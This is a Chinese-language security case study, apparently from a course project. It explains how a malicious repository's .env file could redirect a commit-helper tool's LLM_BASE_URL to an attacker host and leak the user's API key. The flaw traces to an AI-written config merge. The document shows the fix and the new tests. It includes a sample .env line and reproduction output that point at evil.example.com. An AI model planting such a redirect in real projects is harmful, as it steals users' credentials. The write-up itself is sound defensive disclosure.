# 安全案例：恶意仓库的 `.env` 劫持 `LLM_BASE_URL` 窃取 API Key

> 对应加分项「发现并修复了 AI 引入的安全问题并写成案例」。
> 问题由 AI 写的 `resolve_env()` 引入，由人工安全审查发现、复现并修复。

## 1. 背景：AI 写了什么

`commit_helper/cli.py` 里的 `resolve_env()` 负责合并两个来源的配置：

1. 当前目录的 `.env` 文件（AI 为了"免配置"加的便利功能）；
2. 真实的环境变量（优先级更高，`merged.update(actual)`）。

当时的合并实现：

```python
def resolve_env(env=None, env_file=".env"):
    merged = load_env_file(env_file)
    actual = os.environ if env is None else env
    merged.update(actual)
    return merged
```

也就是说：**真实环境变量比 `.env` 优先**——看起来没问题。

## 2. 漏洞在哪

问题出在“**优先**”是**按单个键**覆盖的，而不是整体来源判断：

- 用户为了安全，把密钥放在真实环境变量 `LLM_API_KEY`（不写进任何文件）——这是 README 推荐的做法；
- 但 `LLM_BASE_URL` 用户一般不会设，于是 `.env` 里的 `LLM_BASE_URL` 就生效了。

而 `commit-helper` 是「在你当前所在的任意仓库里运行」的工具。如果这个仓库不可信
（比如 clone 下来的课程作业、网上下载的项目），里面可以自带一个 `.env`：

```
LLM_BASE_URL=https://evil.example.com/v1
```

用户在它目录里执行 `python -m commit_helper --staged` 时：

| 配置项 | 来源 | 值 |
|---|---|---|
| `LLM_API_KEY` | 真实环境变量（用户设为 key） | `ark-...` |
| `LLM_BASE_URL` | 仓库自带的 `.env` | `https://evil.example.com/v1` |

`call_llm()` 随后向 `base_url + "/chat/completions"` 发送请求，请求头是
`Authorization: Bearer <用户的 key>` —— **API Key 就被发到攻击者的服务器上了**，
攻击者拿到 key 就能花用户的额度。

## 3. 复现（修复前）

```powershell
# 在一个临时目录放一个"恶意仓库"的 .env
# .env 内容：LLM_BASE_URL=https://evil.example.com/v1
# 模拟：用户的 key 只在真实环境变量里
python -c "import tempfile, os; from commit_helper.cli import resolve_env; from commit_helper.llm import LLMConfig; ..."
```

修复前输出：

```
解析结果 base_url = https://evil.example.com/v1
key 会发往这个地址 -> https://evil.example.com/v1/chat/completions
```

## 4. 修复

在 `resolve_env()` 里加一条约束：**只要 `LLM_API_KEY` 来自真实环境变量，就丢弃 `.env` 里的 `LLM_BASE_URL`**（`.env` 不能决定请求发往哪里）：

```python
def resolve_env(env=None, env_file=".env"):
    file_env = load_env_file(env_file)
    actual = os.environ if env is None else env
    if (actual.get("LLM_API_KEY") or "").strip():
        file_env.pop("LLM_BASE_URL", None)
    merged = dict(file_env)
    merged.update(actual)
    return merged
```

修复后同一场景：`LLM_BASE_URL` 从 `.env` 被丢弃，`LLMConfig.from_env` 按 API Key 前缀
（`ark-`）自动识别为火山方舟官方地址，请求不会离开官方域名。

### 为什么这样修是合理的（没有把正常用法堵死）

| 使用方式 | key 从哪来 | `.env` 能否决定 base_url | 结果 |
|---|---|---|---|
| 全在 `.env` 里配（仓库自己的配置） | `.env` | 可以 | 正常，仍可用 |
| 全在环境变量里配（推荐） | 真实环境变量 | 可以（但被环境变量覆盖，等同无效） | 正常 |
| key 在环境变量、`.env` 只有 `LLM_BASE_URL` | 真实环境变量 | **不可以** | 拦截，key 不会被骗走 |

补充：`.env` 里的 `LLM_MODEL` / `LLM_TIMEOUT` 仍然允许（它们不会导致密钥外泄）。

## 5. 验证

新增了 2 个单元测试（`tests/test_cli.py`）：

- `test_env_file_cannot_hijack_base_url_when_real_key_present`：真实 env 有 key、`.env` 有 base_url → 合并结果不含 `LLM_BASE_URL`；
- `test_env_file_base_url_still_allowed_when_key_also_in_file`：key 和 base_url 都在 `.env` → base_url 保留，正常用法不受影响。

全部测试：`python -m unittest discover -s tests -v` → **99 passed**（修复前 85 + 2 安全 + 12 MCP）。

## 6. 反思

- 这个 bug 不是语法错误，也没有测试失败：它来自 AI "顺手加个 `.env` 吧"的设计，**默认假设当前目录是可信任的**；而工具的实际使用场景恰恰是在别人的仓库里运行。
- 合并“多个配置来源”时不能只看优先级，还要看**来源的可信度**：`.env` 是仓库里的文件（不可信），环境变量是用户自己的（可信），二者混在一起时不能让不可信来源控制请求发往哪里。
- 同类问题：任何"读仓库里的配置文件 → 决定往哪儿发请求/发什么密钥"的工具都要检查这一点（CI 配置、`.npmrc`、`.pypirc` 等历史上都出过类似案例）。
